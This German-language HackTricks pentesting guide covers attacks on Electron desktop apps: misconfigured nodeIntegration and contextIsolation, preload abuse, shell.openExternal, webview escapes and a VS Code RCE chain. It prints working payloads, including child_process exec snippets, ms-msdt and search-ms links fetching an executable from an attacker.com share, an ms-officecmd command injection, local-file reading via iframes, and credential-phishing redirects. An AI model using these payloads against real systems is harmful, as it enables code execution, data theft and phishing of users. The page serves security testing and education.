# Electron-Desktop-Apps

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Einführung

Electron kombiniert einen privilegierten **Node.js**-Hauptprozess mit **Chromium**-Renderer-Prozessen. Electron ist kein Webbrowser: Anwendungscode kann gezielt Funktionen wie Dateisystem- und Shell-Zugriff bereitstellen. Daher erfordert das Laden nicht vertrauenswürdiger Inhalte eine strengere Gestaltung der Sicherheitsgrenzen als bei einer gewöhnlichen Website.<sup>[[21]](#references)</sup>

Electron-Anwendungscode ist häufig in einem `.asar`-Archiv verpackt. Extrahiere es, bevor du den Quellcode prüfst:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

Die `package.json` der Anwendung gibt ihren Haupteinstiegspunkt an. Diese Datei erstellt üblicherweise Renderer-Fenster und legt deren sicherheitsrelevante `webPreferences` fest.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron hat zwei grundlegende Prozesstypen:

- Hauptprozess (hat uneingeschränkten Zugriff auf NodeJS)
- Renderer-Prozess (sollte aus Sicherheitsgründen nur eingeschränkten Zugriff auf NodeJS haben)

![Electron-Desktop-Apps – Einführung: Renderer-Prozess (sollte aus Sicherheitsgründen nur eingeschränkten Zugriff auf NodeJS haben)](<../../images/image (182).png>)

Ein **Renderer-Prozess** ist ein Browserfenster, das eine Datei lädt:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

Der **Hauptprozess** konfiguriert jeden Renderer-Prozess, üblicherweise beim Erstellen eines `BrowserWindow`. Sichere Einstellungen verringern die Wahrscheinlichkeit, dass ein kompromittierter Renderer zur Ausführung nativen Codes führen kann. Sie machen nicht vertrauenswürdige Inhalte jedoch nicht grundsätzlich sicher.<sup>[[21]](#references)[[22]](#references)</sup>

Prüfe mindestens diese Renderer-Einstellungen:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** ist standardmäßig `false`. Wenn die Einstellung aktiviert wird, erhält Renderer-JavaScript Zugriff auf Node.js-APIs. Außerdem wird dadurch die Sandbox dieses Renderers deaktiviert.
- **`contextIsolation`** ist standardmäßig `true`. Die Einstellung trennt den JavaScript-Kontext der Seite von dem Kontext, den Preload-Skripte und interne Electron-Komponenten verwenden.
- **`preload`** hat keinen Standardpfad. Ein konfiguriertes Preload-Skript wird vor den Seitenskripten ausgeführt und kann über `contextBridge` eng begrenzte APIs bereitstellen.
- **`sandbox`** ist seit Electron 20 standardmäßig `true`. Die Einstellung beschränkt den Zugriff des Renderers auf Betriebssystemressourcen; `nodeIntegration: true` deaktiviert sie.
- **`nodeIntegrationInWorker`** ist standardmäßig `false` und steuert die Node.js-Integration in Web Workers.
- **`nodeIntegrationInSubFrames`** ist standardmäßig `false`.
  - Wenn **`nodeIntegration`** **aktiviert** ist, ermöglicht dies die Nutzung von **Node.js-APIs** auf Webseiten, die innerhalb einer Electron-Anwendung **in iframes geladen** werden.
  - Wenn **`nodeIntegration`** **deaktiviert** ist, werden Preload-Skripte im iframe geladen.

Beispiel für eine Konfiguration:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Einige **RCE-Payloads** von [hier](https://7as.es/electron/nodeIntegration_rce.txt):<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Umgang mit Popups in eingebetteten Vorschauen

Wenn eine Electron-App ausführbares HTML einbettet und `window.open` nur in der Vorschau patcht, kann ein neu erstellter Child-Frame weiterhin eine unveränderte Popup-API bereitstellen. Im gemeldeten ChatGPT-Classic-Client öffnete dieser Aufruf ein Popup ohne Benutzerinteraktion. Dies war clientspezifisch, und die Vorschau wurde später korrigiert. Die Sandbox-Voraussetzungen und ein Beispiel finden Sie unter [Popup-Technik mit Child-Frames](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper).<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Datenverkehr erfassen

Ändern Sie die Start-Main-Konfiguration und fügen Sie die Verwendung eines Proxys hinzu, zum Beispiel:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Statische Nachverfolgung der ASAR-zu-Native-Grenze mit REA

**REA** kann ein ASAR-Archiv oder ein extrahiertes Anwendungsverzeichnis lesen, ohne dessen JavaScript-Bootstrap auszuführen. Der Anwendungsgraph erfasst Paket-Einstiegspunkte, gebündelte Module, `BrowserWindow`- und Preload-Einstellungen, `contextBridge`-Mitglieder, IPC-Registrierungen, Anforderungen nativer Add-ons und Source-Map-Identitäten. Das bietet einen Ausgangspunkt, um eine dem Renderer zugängliche Funktion bis zu einem privilegierten Handler im Hauptprozess nachzuverfolgen.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Übergeben Sie für eine wörtliche Feature-Zeichenfolge den vollständigen Evidence-Datensatz als `application` und ersetzen Sie den Seed durch einen im Ziel beobachteten:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Derselbe `trace_application_feature`-Workflow akzeptiert auch ein beobachtetes literales API-Mitglied, einen IPC-Kanal oder ein Modul als Ausgangspunkt. Gleiche den resultierenden Handler-Pfad, die Validierungskandidaten und die Übergabe an nativen Code mit den zurückgegebenen Quellcodepositionen ab. Ein `invoke` im Renderer lässt sich nur einem einzigen eindeutigen `ipcMain.handle`-/`handleOnce`-Kandidaten auf demselben exakt übereinstimmenden literalen Kanal zuordnen; `send` erfordert entsprechend einen einzigen eindeutigen `ipcMain.on`-/`once`-/`addListener`-Kandidaten. Dynamische oder doppelt vorhandene Handler bleiben ungeklärt. Ein angefordertes `.node`-Mitglied ist kein verifizierter nativer Export; bevor dieser Schluss gezogen wird, muss die passende Hopper/Ghidra-Evidence denselben Artefakt-Digest aufweisen. Statische Erreichbarkeit beweist außerdem nicht, dass der Pfad ausgeführt wurde.<sup>[[24]](#references)[[25]](#references)</sup>

Zur Vertrauensgrenze zwischen Renderer und Main-Prozess sowie zur Handler-Validierung siehe [Electron contextIsolation RCE über IPC](electron-contextisolation-rce-via-ipc.md).

Zur providergebundenen Untersuchung nativen Codes siehe [Reverse-Engineering-Tools und grundlegende Methoden](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Angriffsfläche der automatischen Electron-Updates

Zur Integrität des Release-Feeds, zu Rollbacks, Verwechslungen bei signierten Kanälen und TOCTOU bei Staging-Dateien siehe [Vertrauensgrenzen bei automatischen Electron-Updates](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Lokale Code-Injektion in Electron

Wenn Schreibzugriff auf eine installierte App oder Zugriff zur Instrumentierung besteht, siehe [Lokale Code-Injektion in Electron und Manipulation von Snapshots](electron-local-code-injection-and-snapshot-tampering.md) zu ASAR-/Main-Prozess- und V8-Snapshot-Pfaden sowie zu den betriebssystemspezifischen Links.

## RCE: XSS + nodeIntegration

Wenn **nodeIntegration** auf **on** gesetzt ist, kann das JavaScript einer Webseite Node.js-Funktionen einfach durch Aufruf von `require()` verwenden. So lässt sich beispielsweise unter Windows die Rechner-Anwendung ausführen:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

Das in dieser Einstellung angegebene Skript wird **vor anderen Skripten im Renderer geladen** und hat daher **uneingeschränkten Zugriff auf Node-APIs**:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Daher kann das Skript Node-Features für Seiten verfügbar machen:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **Wenn `contextIsolation` aktiviert ist, funktioniert dies nicht**

## RCE: XSS + contextIsolation

Die _**contextIsolation**_ sorgt für **getrennte Kontexte zwischen den Skripten der Webseite und dem internen JavaScript-Code von Electron**, sodass die JavaScript-Ausführung in einem Kontext die Ausführung im anderen nicht beeinflusst. Diese Funktion ist notwendig, um die Möglichkeit einer RCE auszuschließen.

Wenn die Kontexte nicht isoliert sind, kann ein Angreifer:

1. **Beliebiges JavaScript im Renderer ausführen** (XSS oder Navigation zu externen Websites)
2. **Überschreibe die integrierte Methode**, die im Preload- oder internen Electron-Code verwendet wird, mit einer eigenen Funktion
3. **Löse** die Verwendung der **überschriebenen Funktion** aus
4. RCE?

Es gibt 2 Stellen, an denen integrierte Methoden überschrieben werden können: im Preload-Code oder im internen Code von Electron:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Klickereignis umgehen

Wenn beim Anklicken eines Links Einschränkungen greifen, kannst du sie möglicherweise umgehen, indem du **statt eines normalen Linksklicks einen Mittelklick ausführst**.

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>RCE über shell.openExternal

Weitere Informationen zu diesen Beispielen finden Sie unter [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) und [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Bei der Bereitstellung einer Electron-Desktop-Anwendung ist es entscheidend, die richtigen Einstellungen für `nodeIntegration` und `contextIsolation` festzulegen. Es gilt als erwiesen, dass **clientseitige Remote-Code-Ausführung (RCE)**, die auf Preload-Skripte oder den nativen Code von Electron aus dem Hauptprozess abzielt, durch diese Einstellungen wirksam verhindert wird.

Wenn ein Benutzer mit Links interagiert oder neue Fenster öffnet, werden bestimmte Event-Listener ausgelöst, die für die Sicherheit und Funktionalität der Anwendung entscheidend sind:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Diese Listener werden **von der Desktop-Anwendung überschrieben**, um deren eigene **Geschäftslogik** zu implementieren. Die Anwendung prüft, ob ein aufgerufener Link intern oder in einem externen Webbrowser geöffnet werden soll. Diese Entscheidung wird üblicherweise durch eine Funktion namens `openInternally` getroffen. Gibt diese Funktion `false` zurück, soll der Link extern mithilfe der Funktion `shell.openExternal` geöffnet werden.

**Hier ist ein vereinfachter Pseudocode:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Die Best Practices für die Sicherheit von Electron JS raten davon ab, nicht vertrauenswürdige Inhalte an die Funktion `openExternal` zu übergeben, da dies über verschiedene Protokolle zu RCE führen könnte. Betriebssysteme unterstützen unterschiedliche Protokolle, die RCE auslösen könnten. Ausführliche Beispiele und weitere Erläuterungen zu diesem Thema bietet [diese Ressource](https://positive.security/blog/url-open-rce#windows-10-19042), die Beispiele für Windows-Protokolle enthält, mit denen sich diese Schwachstelle ausnutzen lässt.<sup>[[10]](#references)</sup>

Unter macOS kann die Funktion `openExternal` ausgenutzt werden, um beliebige Befehle auszuführen, etwa mit `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Beispiele für die Ausnutzung von Windows-Protokollen sind:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + anfällige Preload-IPC + shell.openExternal

Diese Schwachstelle wird in **[diesem Bericht](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)** beschrieben.<sup>[[11]](#references)</sup>

**webviewTag** ist ein **veraltetes Feature**, das die Verwendung von **NodeJS** im **Renderer-Prozess** ermöglicht. Es sollte deaktiviert werden, da es erlaubt, ein Skript im Preload-Kontext zu laden, zum Beispiel:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Daher könnte ein Angreifer, dem es gelingt, eine beliebige Seite zu laden, dieses Tag verwenden, um **ein beliebiges Preload-Skript zu laden**.

Dieses Preload-Skript wurde anschließend missbraucht, um einen **verwundbaren IPC-Dienst (`skype-new-window`)** aufzurufen, der **`shell.openExternal`** aufrief, um RCE zu ermöglichen:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Interne Dateien lesen: XSS + contextIsolation

**Das Deaktivieren von `contextIsolation` ermöglicht die Verwendung von `<webview>`-Tags**, ähnlich wie `<iframe>`, um lokale Dateien zu lesen und zu exfiltrieren. Ein Beispiel zeigt, wie sich diese Schwachstelle ausnutzen lässt, um den Inhalt interner Dateien zu lesen:<sup>[[2]](#references)</sup>

![RCE: webviewTag + anfälliger Preload-IPC + shell.openExternal – Interne Dateien lesen: XSS + contextIsolation: Das Deaktivieren von contextIsolation ermöglicht die Verwendung von Tags, ähnlich wie bei , um ...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Darüber hinaus wird eine weitere Methode zum **Lesen einer internen Datei** beschrieben, die eine kritische Schwachstelle beim Lesen lokaler Dateien in einer Electron-Desktop-App aufzeigt. Dabei wird ein Skript eingeschleust, um die Anwendung auszunutzen und Daten zu exfiltrieren:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + altes Chromium**

Wenn die mit der Anwendung ausgelieferte **Chromium**-Version alt ist und bekannte Schwachstellen aufweist, lässt sie sich möglicherweise ausnutzen, um XSS in RCE umzuwandeln.<sup>[[20]](#references)</sup>\
Ein Beispiel findest du in diesem **Bericht**: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**XSS-Phishing durch Umgehung des Regex für interne URLs**

Wenn du XSS findest, aber **weder RCE auslösen noch interne Dateien stehlen kannst**, könntest du trotzdem versuchen, **Zugangsdaten durch Phishing zu stehlen**.<sup>[[1]](#references)</sup>

Untersuche zunächst den Frontend-Code, um festzustellen, was passiert, wenn eine neue URL geöffnet wird:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

Der Aufruf von **`openInternally`** entscheidet, ob ein Plattform-Link im **Desktopfenster** oder eine Drittanbieterressource im Systembrowser geöffnet wird.

Wenn sich der Regex für die URL-Allowlist der Funktion umgehen lässt – etwa weil Punkte in einem Hostnamen nicht maskiert wurden –, könnte ein Angreifer XSS ausnutzen, um auf einer vom Angreifer kontrollierten Infrastruktur eine überzeugende Aufforderung zur Eingabe von Zugangsdaten zu öffnen:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>`file://`-Protokoll

Wie im [Electron-Sicherheitsleitfaden](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols) erwähnt, erhalten Seiten, die über **`file://`** ausgeführt werden, weitreichenden Zugriff auf Dateien. Daher kann **XSS möglicherweise dazu genutzt werden, beliebige Dateien** vom Rechner des Benutzers zu laden. Ein korrekt konzipiertes **benutzerdefiniertes Protokoll** kann den Zugriff auf eine bestimmte Gruppe von Dateien beschränken.<sup>[[21]](#references)</sup>

Informationen zu einem separaten Bypass des Dateizugriffsbereichs im Worker-Kontext von Vorschauen in Desktop-Assistenten finden Sie unter [Vertrauensgrenzen eingebetteter Browser in KI-Assistenten](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## <span class="translation-source-anchor" id="remote-module"></span>Remote-Modul

Das Electron-Remote-Modul ermöglicht es **Renderer-Prozessen, auf APIs des Hauptprozesses zuzugreifen**, und erleichtert so die Kommunikation innerhalb einer Electron-Anwendung. Die Aktivierung dieses Moduls birgt jedoch erhebliche Sicherheitsrisiken. Sie vergrößert die Angriffsfläche der Anwendung und macht sie anfälliger für Schwachstellen wie Cross-Site-Scripting-Angriffe (XSS).

> [!TIP]
> Obwohl das **remote**-Modul einige APIs des Hauptprozesses für Renderer-Prozesse verfügbar macht, ist es nicht ohne Weiteres möglich, allein durch den Missbrauch dieser Komponenten RCE zu erreichen. Die Komponenten könnten jedoch sensible Informationen preisgeben.

> [!WARNING]
> Viele Apps, die noch das remote-Modul verwenden, nutzen es so, dass im Renderer-Prozess **NodeIntegration aktiviert sein muss**, was ein **enormes Sicherheitsrisiko** darstellt.

Electrons integriertes `remote`-Modul wurde zunächst als veraltet eingestuft und dann entfernt; Anwendungen, die dessen Modell weiterhin benötigen, können das separate Paket `@electron/remote` verwenden. Aufgrund der Auswirkungen auf Sicherheit und Leistung sollten Sie vermeiden, nicht vertrauenswürdigen Renderer-Prozessen Remote-artige Funktionen bereitzustellen.

Bei `@electron/remote` muss es zuerst **im Hauptprozess initialisiert werden**:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Der Renderer-Prozess kann dann Objekte aus dem Modul importieren:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

Der **[Blogbeitrag](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** beschreibt einige interessante **Funktionen**, die das Objekt **`app`** aus dem Remote-Modul bereitstellt:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Startet** die Anwendung neu, indem die aktuelle Instanz **beendet** und eine neue **gestartet** wird. Nützlich bei **App-Updates** oder wesentlichen **Zustandsänderungen**.
- **`app.setAppLogsPath([path])`**  
   - **Definiert** oder **erstellt** ein Verzeichnis zum Speichern von **App-Logs**. Die Logs können **abgerufen** oder **geändert** werden, indem **`app.getPath()`** oder **`app.setPath(pathName, newPath)`** verwendet wird.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Registriert** die aktuelle ausführbare Datei als **Standardhandler** für ein bestimmtes **Protokoll**. Bei Bedarf können ein **benutzerdefinierter Pfad** und **Argumente** angegeben werden.
- **`app.setUserTasks(tasks)`**  
   - **Fügt** der **Kategorie „Aufgaben“** in der **Sprungliste** (unter Windows) Aufgaben hinzu. Jede Aufgabe kann steuern, wie die App **gestartet** wird oder welche **Argumente** übergeben werden.
- **`app.importCertificate(options, callback)`**  
   - **Importiert** ein **PKCS#12-Zertifikat** in den **Zertifikatsspeicher** des Systems (nur unter Linux). Ein **Callback** kann verwendet werden, um das Ergebnis zu verarbeiten.
- **`app.moveToApplicationsFolder([options])`**  
   - **Verschiebt** die Anwendung in den **Programme-Ordner** (unter macOS). Dies trägt dazu bei, für Mac-Benutzer eine **Standardinstallation** sicherzustellen.
- **`app.setJumpList(categories)`**  
   - **Legt** unter **Windows** eine **benutzerdefinierte Sprungliste** **fest** oder **entfernt** sie. Es können **Kategorien** angegeben werden, um die Anzeige der Aufgaben für Benutzer zu organisieren.
- **`app.setLoginItemSettings(settings)`**  
   - **Konfiguriert**, welche **ausführbaren Dateien** bei der **Anmeldung** mit welchen **Optionen** gestartet werden (nur unter macOS und Windows).
  
Beispiel:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>systemPreferences-Modul

Die **primäre API** in Electron für den Zugriff auf Systemeinstellungen und das **Auslösen von Systemereignissen**. Methoden wie **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** und **setUserDefault** sind alle **Teil dieses Moduls**.

**Anwendungsbeispiel:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* **Lauscht** auf **native macOS-Benachrichtigungen** über NSDistributedNotificationCenter.  
* Vor **macOS Catalina** konnte man **alle** verteilten Benachrichtigungen mitlesen, indem man **nil** an CFNotificationCenterAddObserver übergab.  
* Nach **Catalina / Big Sur** können Sandbox-Apps weiterhin **viele Ereignisse** (zum Beispiel **Bildschirmsperren und -entsperrungen**, **das Einbinden von Volumes**, **Netzwerkaktivität** usw.) **abonnieren**, indem sie Benachrichtigungen **anhand ihres Namens** registrieren.

### **getUserDefault / setUserDefault**

* **Greift** auf **NSUserDefaults** zu, wo **anwendungsspezifische** oder **globale** Einstellungen unter macOS gespeichert werden.
    
* **getUserDefault** kann sensible Informationen **abrufen**, etwa **Speicherorte kürzlich verwendeter Dateien** oder **den geografischen Standort des Benutzers**.
    
* **setUserDefault** kann diese Einstellungen **ändern** und dadurch möglicherweise die **Konfiguration** einer App beeinflussen.
    
* In **älteren Electron-Versionen** (vor v8.3.0) war nur die **Standard-Suite** von NSUserDefaults **zugänglich**.

## Shell.showItemInFolder

Diese Funktion zeigt die angegebene Datei in einem Dateimanager an. Auf betroffenen Plattformen und Versionen **konnte diese Interaktion die Datei automatisch ausführen**.

Weitere Informationen finden Sie unter [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## Content Security Policy

Electron-Apps sollten über eine **Content Security Policy (CSP)** verfügen, um **XSS-Angriffe zu verhindern**. Die **CSP** ist ein **Sicherheitsstandard**, der dabei hilft, die **Ausführung** von **nicht vertrauenswürdigem Code** im Browser zu **verhindern**.

Sie wird normalerweise **konfiguriert**, entweder in der Datei **`main.js`** oder in der Vorlage **`index.html`**, in der die CSP in einem **Meta-Tag** steht.

Weitere Informationen finden Sie hier:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: Webview-CSP + postMessage-Vertrauen + Laden lokaler Dateien (VS Code 1.63)

Diese Angriffskette aus der Praxis betraf Visual Studio Code 1.63 (CVE-2021-43908) und zeigt, wie ein einzelner durch Markdown ausgelöster XSS-Angriff in einer Webview zu vollständiger RCE eskaliert werden kann, wenn CSP, postMessage und Scheme-Handler falsch konfiguriert sind. Öffentlicher PoC: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Überblick über die Angriffskette
- Erster XSS-Angriff über die Webview-CSP: Die generierte CSP enthielt `style-src 'self' 'unsafe-inline'` und erlaubte damit Inline- und Style-basierte Injektionen in einem `vscode-webview://`-Kontext. Die Payload sendete eine Anfrage an `/stealID`, um die extensionId der Ziel-Webview zu exfiltrieren.
- Konstruktion der URL der Ziel-Webview: Die preisgegebene ID wurde verwendet, um `vscode-webview://<extensionId>/.../<publicUrl>` zu erstellen.
- Zweiter XSS-Angriff über das Vertrauen in postMessage: Die äußere Webview vertraute `window.postMessage` ohne strenge Prüfungen von Origin und Typ und lud Angreifer-HTML mit `allowScripts: true`.
- Laden lokaler Dateien durch Umschreiben von Scheme und Pfad: Die Payload schrieb `file:///...` in `vscode-file://vscode-app/...` um und ersetzte `exploit.md` durch `RCE.html`. Dabei nutzte sie eine unzureichende Pfadvalidierung aus, um eine privilegierte lokale Ressource zu laden.
- RCE in einem Kontext mit aktiviertem Node: Das geladene HTML wurde mit Zugriff auf Node-APIs ausgeführt und ermöglichte so die Ausführung von Betriebssystembefehlen.

Beispiel für ein RCE-Primitiv im abschließenden Kontext
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

Weiterführende Lektüre zu Vertrauensproblemen bei postMessage:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: synthetische Webview-Tastenkombinationen + deklarative Brücken für Extension-Befehle

Eine andere Klasse von VS-Code-Webview-Escapes trat im Juni 2026 auf: **Nicht vertrauenswürdiges JavaScript innerhalb einer Notebook-/Vorschau-Webview konnte privilegierte globale Tastenkombinationen synthetisch auslösen**, weil das Webview-Preload `keydown`-Daten an die Host-Workbench weiterleitete und der Host sie als echte Benutzereingaben behandelte.<sup>[[14]](#references)</sup>

Dies ist Teil einer längeren Geschichte von Angriffen auf Vertrauensgrenzen in IDEs, bei denen projektgesteuerte Inhalte privilegierte Editor-Funktionen erreichen.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Versagen der Vertrauensgrenze

Wenn eine Cross-Origin-/Sandbox-Webview angreifergesteuerte Tastaturfelder (`key`, `code`, `keyCode`, Modifikatortasten, `repeat`) in eine privilegierte `postMessage`-/Message-Port-Brücke kopiert, **ohne `event.isTrusted` zu prüfen**, kann JavaScript innerhalb der Webview Workbench-Tastenkombinationen ausführen mit:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

Das ist besonders nützlich, wenn **synthetische Tastatureingaben vom Browser blockiert werden**. Skriptgesteuerte Tastaturereignisse können normalerweise **keinen beliebigen Text in HTML-`<input>`-Elemente eingeben**, lösen aber weiterhin Tastenkombinationen aus, die `keydown` direkt verarbeiten.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Praktische Missbrauchsmuster

- **Missbrauch der Benutzeroberfläche über Tastenkombinationen:** Statt zu versuchen, Befehle einzutippen, werden globale Tastenkombinationen etwa zum Bestätigen von Benachrichtigungen, zur Navigation in der Befehlspalette, zum Aktivieren einer Schaltfläche mit Fokus oder zur Menünavigation ausgenutzt.
